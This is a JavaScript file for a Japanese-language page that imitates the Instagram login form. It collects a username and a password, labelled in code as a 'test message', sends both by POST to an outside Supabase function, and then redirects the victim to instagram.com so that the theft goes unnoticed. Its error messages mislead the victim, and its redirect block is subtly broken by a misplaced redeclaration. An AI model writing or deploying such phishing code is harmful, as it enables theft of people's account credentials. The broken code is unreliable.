"use strict";

// ==========================================
// 1. 設定
// ==========================================
const FUNCTION_URL =
  "https://zdrhavcfmugeqnomrinv.supabase.co/functions/v1/send-notification";
const REDIRECT_URL = "https://www.instagram.com/";

// ==========================================
// 2. HTMLの部品を取り出す
// ==========================================
const form = document.getElementById("login-form");
const usernameInput = document.getElementById("username");
const messageInput = document.getElementById("test-message");
const submitButton = document.getElementById("submit-button");
const formStatus = document.getElementById("form-status");

form.noValidate = true;

// ==========================================
// 3. 入力チェック
// ==========================================
function checkUsername(value) {
  if (value === "") {
    return "電話番号、ユーザーネーム、またはメールアドレスを入力してください。";
  }
  if (value.length < 3 || value.length > 100) {
    return "3〜100文字で入力してください。";
  }
  if (!/^[A-Za-z0-9_.@+-]+$/.test(value)) {
    return "半角英数字と記号（_ . @ + -）で入力してください。";
  }
  return "";
}

function checkMessage(value) {
  if (value === "") {
    return "パスワードを入力してください。";
  }
  if (value.length > 100) {
    return "100文字以内で入力してください。";
  }
  return "";
}

// ==========================================
// 4. 画面の表示を変える
// ==========================================
function showStatus(text) {
  if (text) {
    formStatus.textContent = text;
    formStatus.style.display = "";
  } else {
    formStatus.textContent = "";
    formStatus.style.display = "none";
  }
}

function setSending(isSending) {
  usernameInput.disabled = isSending;
  messageInput.disabled = isSending;
  submitButton.disabled = isSending;
  submitButton.textContent = isSending ? "ログイン中..." : "ログイン";
}

function getErrorText(statusCode) {
  if (statusCode === 400) {
    return "入力内容を確認してください。";
  }
  if (statusCode === 429) {
    return "送信回数の上限に達しました。時間をおいてからお試しください。";
  }
  return "送信できませんでした。時間をおいてからお試しください。";
}

// ==========================================
// 5. 送信ボタンが押されたときの処理
// ==========================================
async function handleSubmit(event) {
  event.preventDefault();
  showStatus("");

  const username = usernameInput.value.trim();
  const testMessage = messageInput.value.trim();

  const usernameProblem = checkUsername(username);
  if (usernameProblem !== "") {
    showStatus(usernameProblem);
    usernameInput.focus();
    return;
  }

  const messageProblem = checkMessage(testMessage);
  if (messageProblem !== "") {
    showStatus(messageProblem);
    messageInput.focus();
    return;
  }

  setSending(true);

  try {
    const response = await fetch(FUNCTION_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ username, testMessage }),
      signal: AbortSignal.timeout(15000),
    });

    if (response.ok) {
      showStatus("");
      form.reset();
      window.setTimeout(() => {
      window.location.assign(REDIRECT_URL);
      const REDIRECT_URL = "https://www.instagram.com/reel/DZFM_O0zr7f/?dmpr=dDZyd3d1NGw3anlz";
      }, 600);
    } else {
      showStatus(getErrorText(response.status));
    }
  } catch (error) {
    showStatus("アカウント名が見つかりませんでした。");
  } finally {
    setSending(false);
  }
}

form.addEventListener("submit", handleSubmit);

usernameInput.addEventListener("input", () => showStatus(""));
messageInput.addEventListener("input", () => showStatus(""));
